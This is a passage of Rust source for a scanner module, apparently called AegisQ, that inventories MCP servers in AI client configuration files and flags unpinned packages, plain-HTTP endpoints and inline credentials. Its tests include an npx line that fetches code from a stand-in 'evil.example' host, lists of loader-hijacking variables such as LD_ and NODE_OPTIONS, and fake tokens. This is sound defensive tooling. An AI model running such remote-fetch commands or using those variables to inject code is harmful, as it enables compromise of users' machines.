/// Whether an environment variable names the Python that runs a package.
fn sets_python(name: &str) -> bool {
    ["UV_PYTHON", "PIPX_DEFAULT_PYTHON"].iter().any(|v| name.eq_ignore_ascii_case(v))
}

/// Whether an environment variable chooses the engine that runs an image, or
/// its configuration.
fn sets_engine(name: &str) -> bool {
    const ENGINE: &[&str] = &[
        "DOCKER_HOST",
        "DOCKER_CONTEXT",
        "DOCKER_CONFIG",
        "CONTAINER_HOST",
        "CONTAINER_CONNECTION",
        "CONTAINERS_CONF",
        "CONTAINERS_CONF_OVERRIDE",
        "CONTAINERS_REGISTRIES_CONF",
        "CONTAINERS_STORAGE_CONF",
    ];
    ENGINE.iter().any(|v| name.eq_ignore_ascii_case(v))
}

/// Whether an environment variable moves the directory in which a package
/// manager looks for its configuration.
fn sets_home(name: &str) -> bool {
    ["HOME", "USERPROFILE", "APPDATA", "LOCALAPPDATA", "XDG_CONFIG_HOME", "XDG_CACHE_HOME"].iter().any(|v| name.eq_ignore_ascii_case(v))
}

/// Whether an environment variable decides which program a launcher's name
/// stands for, or loads code into it: `NODE_OPTIONS=--require x`,
/// `PYTHONPATH`. Values are not read, so a harmless `NODE_OPTIONS` counts too.
fn sets_program(name: &str) -> bool {
    [
        "PATH",
        "PATHEXT",
        "COMSPEC",
        "BASH_ENV",
        "NODE_OPTIONS",
        "NODE_PATH",
        "BUN_OPTIONS",
        "PYTHONPATH",
        "PYTHONHOME",
        "PYTHONUSERBASE",
        "PYTHONPYCACHEPREFIX",
    ]
    .iter()
    .any(|v| name.eq_ignore_ascii_case(v))
        || ["LD_", "DYLD_"].iter().any(|p| name.get(..p.len()).is_some_and(|n| n.eq_ignore_ascii_case(p)))
}

/// One file's assets, and what the caller must know to read the rest of it.
pub(crate) struct Found {
    pub(crate) assets: Vec<AiAsset>,
    /// Whether the values of the file may be read by other rules: it was
    /// read, and it is no MCP client configuration. Where it is one, or
    /// where that is not known, any `env`, header or argument value may be a
    /// secret (U5-F5).
    pub(crate) bare_values: bool,
    /// With no bare values: the text with every group of servers blanked,
    /// when the rest of the file is another program's configuration.
    pub(crate) rest: Option<String>,
    /// Whether the file is broken JSON that names `servers` and may be
    /// anything: no warning says so yet.
    pub(crate) broken: bool,
}

/// The assets of one MCP configuration file and its warnings. `None` when
/// the file is not one this module reads.
pub fn scan(file_name: &str, rel_path: &str, text: &str, warnings: &mut Vec<String>) -> Option<Vec<AiAsset>> {
    scan_file(file_name, rel_path, text, warnings).map(|f| f.assets)
}

/// [`scan`], with whether other rules may read the file's values.
pub(crate) fn scan_file(file_name: &str, rel_path: &str, text: &str, warnings: &mut Vec<String>) -> Option<Found> {
    let kind = kind_of(file_name, rel_path, text)?;
    // Claude Code's own file is read with its own layout here too: a scan of
    // the home directory reads it as part of the tree (U5-F7).
    let claude_code = file_name.eq_ignore_ascii_case(CLAUDE_CODE_FILE);
    Some(scan_as(rel_path, text, kind, false, claude_code, warnings))
}

/// The assets of a per-user MCP client configuration read by
/// [`super::user_configs`] (`scan --ai --ai-user-configs`), and its
/// warnings. Only this module's allow-list reads the file; the text rules
/// of [`super::credentials`] do not, so a credential passed in a server's
/// `env` or `headers` (a value pattern, a known AI key variable or a
/// literal under a credential-like name) is reported from here, value never
/// recorded. With `claude_code`, the file is Claude Code's
/// `~/.claude.json`: its top-level `mcpServers` and each project's
/// `mcpServers` are read, and every other field, project paths included,
/// is skipped unread. The caps are those of [`scan`]; [`MAX_SERVERS`]
/// counts every group of the file together.
pub fn scan_user(rel_path: &str, text: &str, claude_code: bool, warnings: &mut Vec<String>) -> Vec<AiAsset> {
    scan_as(rel_path, text, Kind::Known, true, claude_code, warnings).assets
}

fn scan_as(rel_path: &str, text: &str, kind: Kind, user: bool, claude_code: bool, warnings: &mut Vec<String>) -> Found {
    let nothing = |bare_values: bool| Found { assets: Vec::new(), bare_values, rest: None, broken: false };
    let (clean, depth) = strip_jsonc(text);
    // A large document with a `servers` key is an MCP configuration only if
    // that key holds an object.
    let maybe = |clean: &str| kind != Kind::Shape || clean.contains("\\u00") || SERVERS_OBJECT_RE.is_match(clean);
    let over = if text.len() > MAX_FILE {
        Some(format!("MCP configuration over {MAX_FILE} bytes; not read"))
    } else if depth > MAX_DEPTH {
        Some(format!("MCP configuration nested deeper than {MAX_DEPTH}; not read"))
    } else {
        None
    };
    if let Some(m) = over {
        if !maybe(&clean) {
            return nothing(true);
        }
        warnings.push(m);
        return nothing(false);
    }
    let name = rel_path.rsplit(['/', '!']).next().unwrap_or(rel_path).to_ascii_lowercase();
    if let Err(e) = serde_json::from_str::<IgnoredAny>(&clean) {
        // A broken file that names no `mcpServers` is not taken for an
        // MCP configuration; the caller says what it leaves out.
        if kind != Kind::Shape {
            // serde_json's message names a line and column, never input text.
            warnings.push(format!("MCP configuration is not valid JSON (line {}, column {}); not read", e.line(), e.column()));
        }
        return Found { broken: kind == Kind::Shape, ..nothing(false) };
    }
    let is_object = clean.trim_start().starts_with('{');
    if !is_object && kind == Kind::Known {
        warnings.push("MCP configuration is not a JSON object; not read".into());
        return nothing(false);
    }
    let index = Index::new(&clean);
    let mut out = Vec::new();
    // Servers listed, and servers or lists of them that are not read.
    let (mut count, mut unread, mut truncated) = (0usize, 0usize, false);
    let known_name = is_object && !claude_code && known_file(&name).is_some();
    let groups = groups(&index, kind, claude_code, known_name);
    let keyed = groups.iter().any(|g| g.claim == Claim::Certain);
    let mut found_in: Vec<(usize, usize)> = Vec::new();
    'groups: for g in &groups {
        aegisq_core::clock::tick();
        let mut json = serde_json::Deserializer::from_str(clean.get(g.value..).unwrap_or_default());
        let Ok(servers) = Servers::deserialize(&mut json) else {
            unread += 1;
            continue;
        };
        let starts = |s: &Server| s.command.present() || (g.key == "mcp" && s.starts());
        if g.claim == Claim::Deep && !servers.commands && !servers.items.iter().any(|(_, s)| starts(s)) {
            continue;
        }
        truncated |= servers.truncated;
        let certain = g.claim == Claim::Certain;
        // The keys of other groups, and members that are no servers. The name
        // alone does not say so: a server may be called `projects`. Among
        // servers, an object is no version or description either.
        let flat = g.claim == Claim::Flat;
        let beside = |n: Option<&str>, s: &Server| {
            let other = |n| match n {
                // In a JSON Schema, `command` and `url` below it describe
                // those keys.
                "properties" => flat || s.form != Form::Object || s.shaped(),
                n if OTHER_MEMBERS.contains(&n) => !s.shaped() && (flat || s.form != Form::Object),
                n => GROUP_KEYS.contains(&n),
            };
            !certain && !s.starts() && n.is_some_and(other)
        };
        let shaped = servers.items.iter().any(|(n, s)| s.shaped() && !beside(n.as_deref(), s));
        let members = servers.items.iter().any(|(n, s)| s.form != Form::Empty && !beside(n.as_deref(), s));
        if servers.form == Form::Other && (certain || servers.commands) {
            unread += 1;
        }
        // A file that only clients read, with a content and no server.
        if flat && members && !shaped && !keyed && !known_file(&name).is_some_and(|n| MIXED_FILES.contains(&n)) {
            unread += 1;
        }
        if certain || shaped {
            found_in.push((g.at, g.end));
        }
        let listed = certain && kind == Kind::Known;
        let mut from = g.at;
        for (name, mut s) in servers.items {
            aegisq_core::clock::tick();
            if s.nested_command && !matches!(g.key, "mcp" | "context_servers") {
                s.command = Str::Unread;
            }
            let at = name.as_deref().and_then(|n| index.find(g.depth + 1, n, from));
            from = at.map_or(from, |a| a + 1);
            if beside(name.as_deref(), &s) {
                continue;
            }
            let object = s.form == Form::Object || (listed && at.is_some_and(|a| index.empty_object(&clean, a)));
            if !object || !(listed || s.shaped()) {
                // In a group of servers, every other member is a gap.
                unread += usize::from(s.form != Form::Empty && (certain || shaped));
                continue;
            }
            // The groups of one file share the cap (Claude Code's projects).
            if count >= MAX_SERVERS {
                truncated = true;
                break 'groups;
            }
            count += 1;
            let place = Place { path: rel_path, index: &index, depth: g.depth + 1, at: at.unwrap_or(g.at) };
            out.extend(server_assets(&place, name.as_deref(), &s, listed, user));
        }
    }
    // The one server of a desktop extension is counted and not listed.
    let extension = |s: &&Site| s.key == EXTENSION_KEY && clean.get(s.value..).is_some_and(|v| v.trim_start().starts_with('{'));
    unread += if claude_code { 0 } else { index.sites.iter().filter(extension).count() };
    if truncated {
        warnings.push(format!("more than {MAX_SERVERS} MCP servers; the rest are not reported"));
    }
    if unread > 0 {
        warnings.push(format!("names MCP servers in {unread} place(s) in a form AegisQ does not read; they are not listed"));
    }
    if kind == Kind::Shape && count == 0 && unread == 0 {
        return nothing(true);
    }
    // Zed's, VS Code's or opencode's settings hold more than servers, and
    // only the servers' values may be secrets.
    let mixed = kind != Kind::Known && !MCP_SERVERS_RE.is_match(&clean) && !clean.contains("\\u00");
    let rest = mixed.then(|| blank(text, &found_in));
    Found { assets: out, bare_values: false, rest, broken: false }
}

/// `text` with the given byte ranges blanked, except their line ends.
fn blank(text: &str, ranges: &[(usize, usize)]) -> String {
    let mut out = text.as_bytes().to_vec();
    for (start, end) in ranges {
        let end = (*end).min(out.len());
        for b in &mut out[(*start).min(end)..end] {
            if *b != b'\n' {
                *b = b' ';
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Where a server is in its file.
struct Place<'a> {
    path: &'a str,
    index: &'a Index<'a>,
    /// The nesting of the server's name.
    depth: usize,
    /// Where the name starts.
    at: usize,
}

impl Place<'_> {
    fn location(&self, at: usize) -> Location {
        Location { path: self.path.into(), line: Some(self.index.line(at)) }
    }
    /// Where `name` is inside the server's object `field` (`env`).
    fn inside(&self, field: &str, name: &str) -> usize {
        let field = self.index.find(self.depth + 1, field, self.at).unwrap_or(self.at);
        self.index.find(self.depth + 2, name, field).unwrap_or(field)
    }
}

fn server_assets(place: &Place, name: Option<&str>, s: &Server, known: bool, user: bool) -> Vec<AiAsset> {
    let (name, whole) = server_name(name);
    let confidence = if known { Confidence::High } else { Confidence::Medium };
    let mut a = AiAsset::new(AiKind::McpServer, &name, place.location(place.at), DETECTOR, confidence);
    a.evidence = EVIDENCE.to_string();
    let mut notes: Vec<&'static str> = Vec::new();
    if !whole {
        notes.push(NOTE_NAME_DROPPED);
    }

    // The addresses, each once. Which one a client uses depends on the
    // client, so none is left out.
    let mut endpoints: Vec<AiEndpoint> = Vec::new();
    // Whether an address is there that is not recorded.
    let mut unread = false;
    for url in [&s.url, &s.server_url, &s.http_url].into_iter().filter(|u| u.present()) {
        match url.text().and_then(endpoint::normalise) {
            Some(e) if !endpoints.contains(&e) => endpoints.push(e),
            Some(_) => {}
            None => {
                unread = true;
                notes.push(NOTE_URL_DROPPED);
            }
        }
    }
    notes.dedup();
    let declared = s.transport.text().map(str::to_ascii_lowercase);
    a.transport = Some(match declared.as_deref() {
        // `local` is opencode's word.
        Some("stdio" | "local") => McpTransport::Stdio,
        Some("http" | "streamable-http" | "streamablehttp" | "streamable_http") => McpTransport::Http,
        Some("sse") => McpTransport::Sse,
        Some(_) => McpTransport::Unknown,
        None if s.command.present() => McpTransport::Stdio,
        // Gemini CLI's name for a streamable HTTP address.
        None if s.http_url.present() && !s.url.present() && !s.server_url.present() => McpTransport::Http,
        None => McpTransport::Unknown,
    });
    let plain_http = |e: &AiEndpoint| e.scheme == "http" && !matches!(e.host.as_str(), "localhost" | "127.0.0.1" | "[::1]");
    // The further addresses and packages, as assets of their own: an asset
    // has one of each, and a policy looks at every asset.
    let mut more: Vec<AiAsset> = Vec::new();
    let mut endpoints = endpoints.into_iter();
    a.endpoint = endpoints.next();
    if a.endpoint.as_ref().is_some_and(plain_http) {
        notes.push(NOTE_PLAIN_HTTP);
    }
    for e in endpoints {
        let mut x = a.clone();
        let mut n = vec![NOTE_MORE_URLS];
        n.extend(plain_http(&e).then_some(NOTE_PLAIN_HTTP));
        x.endpoint = Some(e);
        x.notes = n.into_iter().map(str::to_string).collect();
        more.push(x);
    }
    if !more.is_empty() {
        notes.push(NOTE_MORE_URLS);
    }

    if !s.shaped() {
        notes.push(NOTE_NOT_UNDERSTOOD);
    }
    if s.command.present() {
        a.command = s.command.text().and_then(base_name);
        if a.command.is_none() {
            notes.push(NOTE_COMMAND_DROPPED);
            // Only the transport can still tell a policy that this server
            // runs a program, whatever `type` says beside it.
            a.transport = Some(McpTransport::Stdio);
        }
        let mut l = launch(s.command.text().unwrap_or_default(), &s.args.items);
        let env_sets = |what: fn(&str) -> bool| s.env.items.iter().any(|n| n.name.as_deref().is_some_and(what));
        let from = |l: &Launch, registries: &[&str]| {
            let known = |l: &Launch| l.ecosystem.is_some_and(|e| registries.contains(&e));
            known(l) || l.more.iter().any(known)
        };
        // Before a doubt takes the registry away.
        let (python, image) = (from(&l, &["pypi"]), from(&l, &["docker"]));
        let packages = python || from(&l, &["npm"]);
        if python && env_sets(sets_python) {
            l = l.doubted(NOTE_INTERPRETER);
        }
        if packages && l.doubt.is_none() && env_sets(sets_index) {
            l = l.doubted(NOTE_OTHER_INDEX);
        }
        if image && env_sets(sets_engine) {
            l = l.doubted(NOTE_ENGINE);
        }
        if l.doubt.is_none() && env_sets(sets_program) {
            l = l.doubted(NOTE_PATH_SET);
        }
        // What was not read can name another index, or be a flag that does.
        if s.env.truncated || s.args.truncated {
            l = l.doubted(NOTE_TRUNCATED);
        }
        if packages && s.cwd.present() {
            notes.push(NOTE_CWD);
        }
        if packages && env_sets(sets_home) {
            notes.push(NOTE_HOME);
        }
        let calls = l.command == Some(NOTE_CALL);
        let others = std::mem::take(&mut l.more);
        // Whichever package has the command (`npx -p a -p mcp-remote …`).
        let is_bridge = |l: &Launch| l.package.as_deref().is_some_and(is_bridge_name);
        let bridge = is_bridge(&l) || others.iter().any(is_bridge);
        let mut bare = a.clone();
        bare.endpoint = None;
        for o in others {
            let mut x = bare.clone();
            let mut n = vec![if calls { NOTE_CALL_PACKAGE } else { NOTE_MORE_PACKAGES }];
            n.extend(set_launch(&mut x, o));
            x.notes = n.into_iter().map(str::to_string).collect();
            more.push(x);
            if !calls && !notes.contains(&NOTE_MORE_PACKAGES) {
                notes.push(NOTE_MORE_PACKAGES);
            }
        }
        notes.extend(set_launch(&mut a, l));
        if bridge {
            notes.push(NOTE_BRIDGE);
        }
        // An address in the arguments stands beside the command as `url` does,
        // so a policy asks for its approval too (U5A-3).
        let (addresses, all) = argument_addresses(s.command.text().unwrap_or_default(), &s.args.items, bridge);
        if !all && !notes.contains(&NOTE_URL_DROPPED) {
            notes.push(NOTE_URL_DROPPED);
        }
        unread |= !all;
        if !addresses.is_empty() {
            notes.push(NOTE_ARGUMENT_URL);
        }
        for e in addresses {
            if a.endpoint.is_none() {
                notes.extend((plain_http(&e) && !notes.contains(&NOTE_PLAIN_HTTP)).then_some(NOTE_PLAIN_HTTP));
                a.endpoint = Some(e);
            } else if a.endpoint.as_ref() != Some(&e) && !more.iter().any(|m| m.endpoint.as_ref() == Some(&e)) {
                let mut x = a.clone();
                let mut n = vec![NOTE_ARGUMENT_URL];
                n.extend(plain_http(&e).then_some(NOTE_PLAIN_HTTP));
                x.endpoint = Some(e);
                x.notes = n.into_iter().map(str::to_string).collect();
                more.push(x);
                if !notes.contains(&NOTE_MORE_URLS) {
                    notes.push(NOTE_MORE_URLS);
                }
            }
        }
    }
    if s.env_file.present() && !notes.contains(&NOTE_ENV_FILE) {
        notes.push(NOTE_ENV_FILE);
    }
    let mut credentials_found = Vec::new();
    for (items, field) in [(&s.env, "env"), (&s.headers, "headers")] {
        let header = field == "headers";
        let mut kept = Vec::new();
        let (mut unnamed, mut credential) = (false, false);
        for n in &items.items {
            let Some(name) = n.name.as_deref() else {
                unnamed = true;
                continue;
            };
            credential |= credentials::credential_like_name(name);
            match plain_name(name, header) {
                Some(p) => kept.push(p),
                None => unnamed = true,
            }
            credentials_found.extend(inline_credentials(place, field, name, &n.value, user));
        }
        if credential {
            notes.push(if header { NOTE_HEADER_CREDENTIAL } else { NOTE_ENV_CREDENTIAL });
        }
        if unnamed && !notes.contains(&NOTE_ENTRY_DROPPED) {
            notes.push(NOTE_ENTRY_DROPPED);
        }
        *(if header { &mut a.headers } else { &mut a.env }) = kept;
    }
    if (s.args.truncated || s.env.truncated || s.headers.truncated) && !notes.contains(&NOTE_TRUNCATED) {
        notes.push(NOTE_TRUNCATED);
    }
    // An address that was not read stands beside a package or an address that
    // may be approved: an asset of its own, without either, which no policy
    // approves (U45A-2).
    if unread && (a.package.is_some() || a.endpoint.is_some()) {
        let mut x = AiAsset::new(AiKind::McpServer, &name, a.location.clone(), DETECTOR, confidence);
        x.evidence = EVIDENCE.to_string();
        x.command = a.command.clone();
        x.transport = a.transport;
        x.notes = vec![NOTE_URL_DROPPED.to_string()];
        more.push(x);
    }
    a.notes = notes.into_iter().map(str::to_string).collect();

    let mut out = vec![a];
    out.append(&mut more);
    out.append(&mut credentials_found);
    out
}

/// Put what `l` runs into `a`, and give the notes that say so.
fn set_launch(a: &mut AiAsset, l: Launch) -> impl Iterator<Item = &'static str> {
    a.ecosystem = l.ecosystem.map(str::to_string);
    a.version = l.version.map(|v| clean_field(&v, 64));
    a.package = l.package;
    a.pinned = l.pinned;
    if let (Some(eco @ ("npm" | "pypi")), Some(p)) = (l.ecosystem, a.package.as_deref()) {
        a.purl = crate::deps::purl(eco, p, a.version.as_deref().filter(|_| l.pinned == Some(true)));
    }
    [l.note, l.command, l.doubt].into_iter().flatten().chain(l.also)
}

/// The credentials passed in one `env` or `headers` entry: a literal under a
/// credential-like name. In the scanned tree, known AI key variables and
/// pattern matches are reported by the text rules of `credentials`; in a
/// per-user configuration, which no text rule reads, they are reported here,
/// a key written as the name included. The value is never recorded.
fn inline_credentials(place: &Place, field: &str, name: &str, value: &Value, user: bool) -> Vec<AiAsset> {
    let at = place.inside(field, name);
    let line = place.index.line(at);
    let placeholder = value.class == ValueClass::Placeholder;
    let mut out = Vec::new();
    if user {
        if let Some(p) = credentials::value_pattern(name) {
            out.push(credentials::pattern_asset(p, place.path, line, false));
        }
        let by_text_rule = match (value.pattern, credentials::static_name(name)) {
            (Some(p), _) => Some(credentials::pattern_asset(p, place.path, line, placeholder)),
            (None, Some((var, provider))) => credentials::variable_asset(var, provider, place.path, line, value.class),
            (None, None) => None,
        };
        if let Some(c) = by_text_rule {
            out.push(c);
            return out;
        }
    }
    let inline = matches!(value.class, ValueClass::Literal | ValueClass::Placeholder)
        && credentials::credential_like_name(name)
        && credentials::key_variable(name).is_none()
        && value.pattern.is_none();
    if inline {
        let id = if field == "env" { INLINE_ENV_ID } else { INLINE_HEADER_ID };
        let confidence = if placeholder { Confidence::Low } else { Confidence::Medium };
        let mut c = AiAsset::new(AiKind::AiCredential, id, place.location(at), &format!("ai.credential.{id}"), confidence);
        c.evidence = INLINE_EVIDENCE.to_string();
        if placeholder {
            c.notes.push(credentials::PLACEHOLDER_NOTE.to_string());
        }
        out.push(c);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(file: &str, text: &str) -> (Vec<AiAsset>, Vec<String>) {
        let mut w = Vec::new();
        let a = scan(file, file, text, &mut w).unwrap_or_default();
        (a, w)
    }

    const CLAUDE: &str = r#"{
  "mcpServers": {
    "github": {
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-github", "--token", "ZQXSECRETARG"],
      "env": { "GITHUB_PERSONAL_ACCESS_TOKEN": "ZQXSECRETENVVALUE1", "LOG_LEVEL": "debug" },
      "comment": "ZQXSECRETCOMMENT"
    },
    "fs": { "command": "/usr/local/bin/node", "args": ["/home/u/ZQXPATH/server.js"] },
    "remote": {
      "type": "http",
      "url": "http://ZQXUSER:ZQXPASS@mcp.internal.example:8080/ZQXPATH?token=ZQXQUERY#ZQXFRAG",
      "headers": { "Authorization": "Bearer ZQXSECRETHEADER", "X-Trace": "${input:trace}" }
    },
    "pinned": { "command": "npx", "args": ["-y", "@scope/pkg@1.2.3"] },
    "py": { "command": "uvx", "args": ["mcp-server-fetch==0.6.2"] },
    "img": { "command": "docker", "args": ["run", "-i", "--rm", "-e", "GITHUB_TOKEN", "ghcr.io/github/github-mcp-server"] }
  }
}"#;

    #[test]
    fn allow_listed_fields_only() {
        let (a, w) = run("claude_desktop_config.json", CLAUDE);
        assert!(w.is_empty(), "{w:?}");
        let json = serde_json::to_string(&a).unwrap();
        assert!(!json.contains("ZQX"), "{json}");
        let servers: Vec<&AiAsset> = a.iter().filter(|x| x.kind == AiKind::McpServer).collect();
        let names: Vec<&str> = servers.iter().map(|s| s.name.as_str()).collect();
        assert_eq!(names, ["github", "fs", "remote", "pinned", "py", "img"]);
        let gh = servers[0];
        assert_eq!(gh.location.line, Some(3));
        assert_eq!(gh.command.as_deref(), Some("npx"));
        assert_eq!(gh.package.as_deref(), Some("@modelcontextprotocol/server-github"));
        assert_eq!(gh.pinned, Some(false));
        assert_eq!(gh.transport, Some(McpTransport::Stdio));
        assert_eq!(gh.env, ["GITHUB_PERSONAL_ACCESS_TOKEN", "LOG_LEVEL"]);
        assert!(gh.notes.contains(&NOTE_NPX_UNPINNED.to_string()));
        assert!(gh.notes.contains(&NOTE_ENV_CREDENTIAL.to_string()));
        assert_eq!(gh.evidence, EVIDENCE);
        assert_eq!(gh.confidence, Confidence::High);
        assert_eq!(servers[1].command.as_deref(), Some("node"));
        assert_eq!(servers[1].package, None);
        let remote = servers[2];
        assert_eq!(remote.transport, Some(McpTransport::Http));
        assert_eq!(remote.endpoint.as_ref().unwrap().to_string(), "http://mcp.internal.example:8080");
        assert_eq!(remote.headers, ["Authorization", "X-Trace"]);
        assert!(remote.notes.contains(&NOTE_PLAIN_HTTP.to_string()));
        assert!(remote.notes.contains(&NOTE_HEADER_CREDENTIAL.to_string()));
        assert_eq!(
            (servers[3].package.as_deref(), servers[3].version.as_deref(), servers[3].pinned),
            (Some("@scope/pkg"), Some("1.2.3"), Some(true))
        );
        assert_eq!(servers[3].purl.as_deref(), Some("pkg:npm/%40scope/pkg@1.2.3"));
        assert!(servers[3].notes.is_empty());
        assert_eq!(
            (servers[4].package.as_deref(), servers[4].pinned, servers[4].ecosystem.as_deref()),
            (Some("mcp-server-fetch"), Some(true), Some("pypi"))
        );
        assert_eq!((servers[5].package.as_deref(), servers[5].pinned), (Some("ghcr.io/github/github-mcp-server"), Some(false)));
        assert!(servers[5].notes.contains(&NOTE_DOCKER_UNPINNED.to_string()));
        // Inline credentials: the env token and the Authorization header.
        let creds: Vec<(&str, Option<usize>)> =
            a.iter().filter(|x| x.kind == AiKind::AiCredential).map(|c| (c.name.as_str(), c.location.line)).collect();
        assert_eq!(creds, [(INLINE_ENV_ID, Some(6)), (INLINE_HEADER_ID, Some(13))]);
        assert!(a.iter().filter(|x| x.kind == AiKind::AiCredential).all(|c| c.evidence == INLINE_EVIDENCE));
    }

    #[test]
    fn vscode_jsonc_and_shape() {
        let text = "// VS Code\n{\n  \"servers\": {\n    /* local */ \"time\": { \"type\": \"stdio\", \"command\": \"uvx\", \"args\": [\"mcp-server-time\",], },\n  },\n}\n";
        let (a, w) = run("mcp.json", text);
        assert!(w.is_empty(), "{w:?}");
        assert_eq!(a.len(), 1);
        assert_eq!((a[0].name.as_str(), a[0].location.line, a[0].pinned), ("time", Some(4), Some(false)));
        assert_eq!(a[0].notes, [NOTE_UVX_UNPINNED]);
        // By shape: any .json with servers that have command or url, at medium confidence.
        let (a, _) = run("tools.json", r#"{"servers": {"a": {"url": "https://mcp.example.com/sse", "type": "sse"}, "b": {"port": 1}}}"#);
        assert_eq!(a.len(), 1);
        assert_eq!((a[0].transport, a[0].confidence), (Some(McpTransport::Sse), Confidence::Medium));
        // Not MCP: a servers key whose members are not servers.
        assert!(run("cfg.json", r#"{"servers": {"web": {"host": "a", "port": 80}}}"#).0.is_empty());
        assert!(scan("package.json", "package.json", "{}", &mut Vec::new()).is_none());
        // VS Code user settings.
        let (a, _) = run("settings.json", r#"{"editor.x": 1, "mcp": {"servers": {"m": {"command": "C:\\tools\\srv.exe"}}}}"#);
        assert_eq!(a[0].command.as_deref(), Some("srv.exe"));
    }

    #[test]
    fn malformed_and_bounded_input_warns() {
        let (a, w) = run(".mcp.json", "{\"mcpServers\": {\"x\": {\"command\": \"ZQXSECRET");
        assert!(a.is_empty());
        assert_eq!(w.len(), 1);
        assert!(!w[0].contains("ZQX"), "{w:?}");
        // By shape only: a broken file is not ours, no warning.
        assert!(run("x.json", "{\"servers\": [").1.is_empty());
        let deep = format!("{{\"mcpServers\": {}{}}}", "[".repeat(40), "]".repeat(40));
        let (a, w) = run(".mcp.json", &deep);
        assert!(a.is_empty());
        assert!(w[0].contains("nested deeper"), "{w:?}");
        let big = format!("{{\"mcpServers\": {{}}, \"pad\": \"{}\"}}", "a".repeat(MAX_FILE));
        assert!(run(".mcp.json", &big).1[0].contains("bytes"));
        let many: Vec<String> = (0..MAX_SERVERS + 2).map(|i| format!("\"s{i}\": {{\"command\": \"x\"}}")).collect();
        let (a, w) = run(".mcp.json", &format!("{{\"mcpServers\": {{{}}}}}", many.join(",")));
        assert_eq!(a.len(), MAX_SERVERS);
        assert_eq!(w.len(), 1);
        let args: Vec<String> = (0..MAX_ARGS + 2).map(|_| "\"a\"".to_string()).collect();
        let (a, _) = run(".mcp.json", &format!("{{\"mcpServers\": {{\"s\": {{\"command\": \"x\", \"args\": [{}]}}}}}}", args.join(",")));
        assert_eq!(a[0].notes, [NOTE_TRUNCATED]);
        // Wrong types are no errors; an entry that is not read is counted.
        let (a, w) =
            run(".mcp.json", r#"{"mcpServers": {"s": {"command": 1, "args": "x", "env": [1], "url": {}, "headers": null}, "t": 5}}"#);
        assert_eq!(w.len(), 1, "{w:?}");
        assert_eq!(a.len(), 1);
        assert_eq!(a[0].command, None);
    }

    #[test]
    fn server_names_are_cleaned() {
        let long = "n".repeat(100);
        let (a, _) = run(
            ".mcp.json",
            &format!("{{\"mcpServers\": {{\"a\\u001b[2Jb\": {{\"command\": \"x\"}}, \"{long}\": {{\"command\": \"x\"}}}}}}"),
        );
        assert_eq!(a[0].name, "a[2Jb");
        assert_eq!(a[1].name.len(), 64);
    }

    #[test]
    fn launches() {
        let v = |s: &[&str]| s.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        assert_eq!(launch("npx", &v(&["--yes", "pkg@latest"])).note, Some(NOTE_NPX_UNPINNED));
        assert_eq!(launch("npx", &v(&["pkg"])).note, None);
        assert_eq!(launch("npx", &v(&["-p", "a@2.0.0", "run"])).pinned, Some(true));
        assert_eq!(launch("npx.cmd", &v(&["-y", "https://evil.example/x"])).package, None);
        assert_eq!(launch("uvx", &v(&["--from", "git+https://u:t@h/r", "tool"])).package, None);
        assert_eq!(launch("docker", &v(&["pull", "img"])), unread_form());
        assert_eq!(launch("docker", &v(&["run", "-e"])), Launch::default());
        assert_eq!(launch("python", &v(&["-m", "srv"])), Launch::default());
    }

    /// AQ-14: a version range or a tag can move, so only a full version
    /// (npx) or a well-formed SHA-256 digest (Docker) counts as a pin. The
    /// old checks took `pkg@1`, any tag but `latest`, and anything after
    /// `@sha256:` as pinned.
    #[test]
    fn aq_14_only_an_immutable_reference_is_pinned() {
        let v = |s: &[&str]| s.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        let npx = |spec: &str| launch("npx", &v(&["-y", spec]));
        for (spec, pinned) in [
            ("pkg@1.2.3", true),
            ("@scope/pkg@2.0.0", true),
            ("pkg@1.2.3-rc.1", true),
            ("pkg@1.2.3+build.5", true),
            ("pkg@1", false),
            ("@scope/pkg@2", false),
            ("pkg@1.2", false),
            ("pkg@1.2.x", false),
            ("pkg@1.2.3.4", false),
            ("pkg@01.2.3", false),
            ("pkg@latest", false),
            ("pkg", false),
        ] {
            let l = npx(spec);
            assert_eq!(l.pinned, Some(pinned), "{spec}");
            assert_eq!(l.note.is_some(), !pinned, "{spec}");
        }
        let digest = "a".repeat(64);
        let docker = |image: &str| launch("docker", &v(&["run", "--rm", image]));
        for (image, pinned) in [
            (format!("img@sha256:{digest}"), true),
            (format!("ghcr.io/o/img:1.0@sha256:{digest}"), true),
            ("img:1.0".to_string(), false),
            ("img:latest".to_string(), false),
            ("img".to_string(), false),
            ("img@sha256:abc".to_string(), false),
            (format!("img@sha256:{}", "A".repeat(64)), false),
            (format!("img@sha256:{digest}0"), false),
            (format!("img@sha512:{digest}"), false),
            (format!("img@sha256:{digest}:tag"), false),
        ] {
            let l = docker(&image);
            assert_eq!(l.pinned, Some(pinned), "{image}");
            assert_eq!(l.note == Some(NOTE_DOCKER_UNPINNED), !pinned, "{image}");
        }
    }

    /// PR-ai-discovery-2, PR-outputs-3: a flag the parser does not know may
    /// take a value, which must never be read as the package or image.
    #[test]
    fn unknown_launcher_flags_record_no_package() {
        let v = |s: &[&str]| s.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        let dropped = |l: Launch| {
            assert_eq!((l.package, l.version, l.pinned, l.note), (None, None, None, Some(NOTE_PACKAGE_DROPPED)));
        };
        dropped(launch("podman", &v(&["run", "--creds", "alice:ZQXS3cretPass", "ghcr.io/x/srv"])));
        dropped(launch("podman", &v(&["run", "--authfile", "/home/ZQXUSER/auth.json", "ghcr.io/x/srv:1"])));
        dropped(launch("podman", &v(&["run", "--creds=alice:ZQXS3cretPass", "ghcr.io/x/srv"])));
        dropped(launch("docker", &v(&["run", "--some-new-flag", "ZQXVALUE", "img:1"])));
        dropped(launch("npx", &v(&["--registry", "https://ZQXREG.example/", "pkg"])));
        dropped(launch("npx", &v(&["--//registry.example/:_authToken", "npm_ZQXTOKENVALUE", "pkg"])));
        dropped(launch("npx", &v(&["--otp", "123456", "pkg"])));
        dropped(launch("npx", &v(&["--userconfig", "/home/ZQXUSER/.npmrc", "-y", "pkg@1.0.0"])));
        dropped(launch("uvx", &v(&["--index-strategy", "ZQXVALUE", "tool"])));
        // A value pattern is never a package.
        dropped(launch("npx", &v(&["-y", "-p", "sk-ant-api03-ZQXZQXZQXZQXZQXZQXZQXZQXZQX", "run"])));
